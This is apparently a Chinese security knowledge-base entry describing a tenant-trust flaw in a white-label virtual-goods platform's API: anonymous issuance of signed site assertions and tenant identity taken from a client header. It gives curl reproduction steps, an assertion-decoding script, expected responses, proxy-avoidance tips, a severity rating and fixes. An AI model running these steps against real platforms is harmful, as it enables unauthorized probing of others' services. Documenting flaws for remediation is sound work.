# 站点断言匿名签发 + 租户身份由客户端请求头任意指定

## 0. 适用指纹

「一个统一 API 域 + 多个白标品牌站」的代充/虚拟商品平台：同一后端、共享订单库与断言签名密钥，前端 bundle 注入两个自定义头：

```
X-Site-Host: <当前品牌站 hostname>
X-Site-Assertion: <缓存的签名串，前端缓存约 480s>
```

路由形态（路径固定，均为 `/api/*`）：

| 路径 | 方法 | 作用 |
|---|---|---|
| `/api/content/site?host=<SITE>` | GET | 品牌内容包，**同时匿名下发 `data.siteAssertion`** |
| `/api/orders/{orderNo}?lite=1` | GET | 订单读取 |
| `/api/orders/{orderNo}/paid-claim` | POST | 支付态推进 |
| `/api/orders/{orderNo}/deliveries/reveal` | POST | 交付物领取 |
| `/api/products/listed` | GET | 商品目录 |
| `/api/orders/query` | GET/POST | 订单查询 |

断言形态：两段式 `<base64url(payload)>.<base64url(hmac)>`；payload 明码可读，典型为
`{"v":1,"host":"<SITE>","siteType":"platform","exp":<unix>,"nonce":"<随机串>"}`，TTL ≈ 600s。

## 1. 前置条件

- 零账号 / 零 Cookie / 零 Authorization / 零验证码。
- **必须直连**：所有 curl 加 `--noproxy '*'`。本类目标经平台/企业代理会改写响应体，是最常见的假阴性来源。
- 至少两个已注册品牌 host（下称 `<SITE_A>` / `<SITE_B>`）。
- 一笔**自有**测试订单的 `orderNo` + `lookupToken`（用于证明断言是唯一租户上下文；不要用他单）。
- 串行间隔 ≥3.2s，避免限流。

## 2. 复现步骤

### 2.1 匿名领取断言（任意品牌）

```bash
API=https://<API_HOST>; SITE=<SITE_A>
curl -sS --noproxy '*' "$API/api/content/site?host=$SITE" \
  -H "Origin: https://$SITE" \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36' \
  -o site.json -w '\n[%{http_code} %{size_download}B]\n'
```

命中：`200`，`data.siteAssertion` 非空。本地解码校验：

```bash
python3 - <<'PY'
import json, base64, time
a = json.load(open('site.json'))['data']['siteAssertion']
p = a.split('.')[0]; p += '=' * (-len(p) % 4)
pl = json.loads(base64.urlsafe_b64decode(p))
print(json.dumps(pl, ensure_ascii=False))
print('ttl ≈', pl.get('exp', 0) - int(time.time()), 's')
PY
```

判据：`ttl ≈ 600s`；payload **没有** user / session / ip / ua / device 任何绑定字段。对每个已注册品牌重复一次，应全部签发（本项目实测 4/4 品牌 200，`siteType` 均为 `platform`）。

### 2.2 核心判据：请求头优先于 query，租户身份 = 一个可任意填的字符串

```bash
# 参数写 SITE_A，请求头写 SITE_B
curl -sS --noproxy '*' "$API/api/content/site?host=$SITE_A" \
  -H "X-Site-Host: $SITE_B" -H "Origin: https://$SITE_A"
```

命中：`200`，返回的 `siteAssertion` 解码后 `payload.host == <SITE_B>`。

结论：想知道后端把你当哪个租户，只需改一个请求头；不需要任何凭证，也不需要该租户的任何授权。

### 2.3 头 / 参数各自单独生效（排除"必须成对"的误判）

```bash
curl -sS --noproxy '*' "$API/api/content/site?host=$SITE_A"                       # 只传 ?host= → 签发 SITE_A
curl -sS --noproxy '*' "$API/api/content/site" -H "X-Site-Host: $SITE_A"           # 只传头   → 签发 SITE_A
```

两者均为 200 且 `payload.host = <SITE_A>`。说明签发面按"客户端声明值"取租户，两个入口都可用。

### 2.4 断言是订单全家族的强制前置，且是唯一租户上下文（4 组对照）

设自有单 `ORDER=<orderNo>`、`TOK=<lookupToken>`，`AS_A`/`AS_B` 分别为 2.1 取到的两个品牌断言。

| # | 请求 | 期望 |
|---|---|---|
| 1 | `GET /api/orders/$ORDER?lite=1` + `X-Order-Lookup-Token: $TOK`，**不带断言** | `401 {"code":"SITE_ASSERTION_REQUIRED","message":"站点凭证缺失，请刷新页面后重试。"}` |
| 2 | 同上 + `X-Site-Assertion: AS_A` + `X-Site-Host: <SITE_B>`（头与断言不一致） | `200` 返回 **SITE_A** 的完整订单（orderNo/脱敏邮箱/amount/paymentChannel/lookupToken/paidClaimedAt）→ 证明 `X-Site-Host` 头对租户判定零作用 |
| 3 | 同上 + `AS_A`，**完全不传 `X-Site-Host`** | `200` 同一订单 → 进一步证明该头是装饰 |
| 4 | 同上 + `X-Site-Assertion: AS_B` + `X-Site-Host: <SITE_A>` | `404 {"code":"ORDER_NOT_FOUND"}` → 真正生效的是**断言 payload.host** |

写侧同源：`POST /api/orders/$ORDER/paid-claim` 空 body `{}`，带 `AS_B`（跨租户）→ `404 ORDER_NOT_FOUND`；带 `AS_A` → `200`。

### 2.5 白名单与"沉默降级"（避免误判为不可利用）

以下 host 均返回 `200`，但响应体**只有 `data.content`（商品目录），不含 `siteAssertion`**：

- API 主域 / 裸 API 域（`www.<api>`、`<api>`）
- `admin.<api>`
- 随机不存在域 `evil-nonexistent-xyz.example`
- `host` 参数与 `X-Site-Host` 都为空 / 缺失

判据：不是 4xx，而是静默降级。看到 200 别急着判成功，必须检查 `data.siteAssertion` 是否存在。

### 2.6 隔离对照：确认这是信任模型缺陷，不是跨租户读

| 操作 | 用 SITE_A 断言 | 用 SITE_B 断言 |
|---|---|---|
| `GET /api/orders/$ORDER?lite=1`（单属 SITE_A） | 200 | 404 ORDER_NOT_FOUND |
| `POST /api/orders/$ORDER/paid-claim` | 200 | 404 ORDER_NOT_FOUND |

订单对象层的租户隔离真实有效。因此本条的危害是「租户身份可被任意声明、断言可无限匿名领取」，**不是**「能读到别人订单」。报告里必须这样写，否则会被打回为误报。

## 3. 判据汇总（一句话）

`GET /api/content/site` 在零身份下对任意已注册品牌签发 `siteAssertion`，租户归属完全由客户端 `X-Site-Host`（优先于 `?host=`）决定、可任意指定，而该断言又是订单全家族（读单/paid-claim/交付/商品）唯一的租户上下文、不绑会话/IP/客户端并可无限量领取 —— 四者同时成立即命中。

## 4. 失败原因排查

| 现象 | 原因 |
|---|---|
| 全部请求 000 / 响应体异常 / 502 | 走了记录代理，必须 `--noproxy '*'` 直连 |
| 200 但无 `siteAssertion` | host 不在白名单（含 API 主域/admin/随机域），属沉默降级；换已注册品牌 host |
| `401 SITE_ASSERTION_REQUIRED` | 断言缺失或已过期（TTL≈600s），重新领取 |
| `404 ORDER_NOT_FOUND` | 断言 payload.host 与订单所属租户不一致；用单所属品牌断言 |
| `400 INVALID_INPUT` | 断言已通过，问题在业务参数（如 6 位数字查询密码 / 非法 SKU） |
| 断言解码乱码 | 只取第一段（`split('.')[0]`）做 base64url 解码，不要整串解 |
| 签名校验失败 | `?host=` 与 `X-Site-Host` 建议保持完全一致（大小写/端口），部分实现按原字符串进 HMAC |

## 5. 影响与定级

- 断言不绑会话、不绑 IP、不绑客户端指纹，TTL ≈ 600s，同一 host 可无限量匿名领取。
- 多个品牌共用同一后端与同一断言密钥，因此**任一品牌的断言在订单全家族（`GET /api/orders/{no}`、`paid-claim`、`deliveries/reveal`、`products/listed`、`orders/query`）均为合法身份**。
- 真正的访问门槛只剩 `orderNo` + `lookupToken`（12 位 hex）这一组合凭据；`lookupToken` 在建单 201 响应中明文返回，并出现在售后工单、浏览器历史、二维码回调等多处。
- 定 **medium**：本条未取得任何他租户订单数据（跨租户断言一律 404），危害是**信任模型缺陷**（租户身份不是认证主体）+ 组合凭据单点失效风险，不构成已验证的数据泄露。只有拿到他租户 orderNo+lookupToken 才升级。

## 6. 修复建议（报告侧）

1. 断言签发绑定会话/客户端：一次性 nonce、服务端存储、短 TTL，不可只做 Host 声明型 HMAC。
2. 服务端忽略客户端 `X-Site-Host`，租户上下文取自已签发断言对应的服务端记录。
3. 订单读取/写入在 `orderNo`+`lookupToken` 之外，增加与断言主体的一致性校验。

## 7. 与既有条目的关系（防重复）

- `site-assertion-anon-issue-order-gate-bypass`（kb#27796）：同一后端的「匿名签发断言 → 下单 Turnstile 闸门空转」，主体是**下单风控配置**。
- `claude360-order-unpaid-redeemcode-internal-payconfig-leak`（kb#27802）：`/api/redeem/verify` 不校验断言、不做租户绑定，**单凭兑换码读整单**。
- 本条：**断言签发面本身**——租户身份由客户端请求头任意指定，且被订单全家族当作唯一租户上下文。三个不同接口 / 不同机理，不重复。